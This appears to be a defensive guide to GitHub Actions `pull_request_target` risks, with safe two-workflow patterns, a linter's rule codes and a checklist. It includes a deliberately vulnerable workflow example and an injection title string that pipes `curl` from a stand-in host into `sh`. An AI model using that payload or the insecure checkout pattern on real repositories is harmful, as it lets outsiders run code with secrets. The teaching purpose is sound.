# The `pull_request_target` checklist

`pull_request_target` exists for one reason: a maintainer wants to label, comment
on, or otherwise react to a pull request that comes from a fork, and the default
`pull_request` event gives forks a read-only token with no secrets. So GitHub
added a trigger that runs **in the context of the base branch**, with
`GITHUB_TOKEN` write access and repository secrets available.

That is also the whole problem. The code that runs is the base branch's
workflow — but the *inputs* (title, body, branch name, changed files) come from
the fork, and the moment the workflow checks out the fork's commit, the fork
author is choosing what executes with those secrets.

## The three-line version

```yaml
on: pull_request_target          # has secrets and a write token
steps:
  - uses: actions/checkout@<sha>
    with:
      ref: ${{ github.event.pull_request.head.sha }}   # now fork code is on the runner
  - run: npm install && npm test                      # and it just executed a postinstall
```

Three findings in `workflowlint`: `WF001` (the checkout), `WF003` (if the event
payload reaches a `run:`), and `WF004`/`WF005` for the permissions the job was
given while doing it.

## What to do instead

The pattern that keeps the maintainer workflow *and* the safety:

1. **Unprivileged job** on plain `pull_request`: builds, tests, produces an
   artifact. Fork code runs here; it has no secrets and a read-only token.
2. **Privileged job** on `workflow_run`, triggered when that first workflow
   finishes: downloads the artifact, and comments or labels. It never checks
   out the fork's commit, so there is nothing to execute.

```yaml
# .github/workflows/test.yml — runs fork code, holds nothing
on: pull_request
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - run: make test
      - uses: actions/upload-artifact@b4b15b8c7c6ac21ea08fcf65892d2ee8f75cf882 # v4.4.3
        with:
          name: results
          path: results.json
```

```yaml
# .github/workflows/label.yml — holds the token, runs no fork code
on:
  workflow_run:
    workflows: [test]
    types: [completed]
permissions:
  contents: read
  pull-requests: write
jobs:
  label:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@fa0a91b85d4f404e444e00e005971372dc801d16 # v4.1.8
        with:
          run-id: ${{ github.event.workflow_run.id }}
          github-token: ${{ secrets.GITHUB_TOKEN }}
      - run: cat results.json
      # label the PR number *from the artifact*, never from the event payload
```

Note the last line: the second job must not trust
`github.event.workflow_run.pull_requests[0].number` blindly either — the artifact
is the only channel that went through the unprivileged job, so read the number
from there.

## The other half: strings into shells

Even without a checkout, this is a bug:

```yaml
- run: echo "Thanks ${{ github.event.pull_request.title }}"
```

A title of `"; curl http://x | sh; echo "` executes. `${{ }}` is substituted
*before* bash parses the script, so quoting inside the YAML does not help.
Pass it through `env:` and quote the variable:

```yaml
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Thanks $TITLE"
```

`workflowlint` reports this as `WF003`, and it is deliberately silent on the
`env:` form — the whole point is that the safe form must not be flagged.

## Checklist

- [ ] `pull_request_target` jobs check out the **base** branch only
- [ ] No `run:` step interpolates `github.event.*`, `github.head_ref`, or
      `inputs.*` directly
- [ ] `permissions:` is explicit, and no job has `write-all`
- [ ] Actions are pinned to a commit sha where the job holds `id-token: write`
- [ ] The privileged follow-up reads PR numbers from an artifact, not from the
      event payload

```bash
workflowlint scan . --fail-on error
```
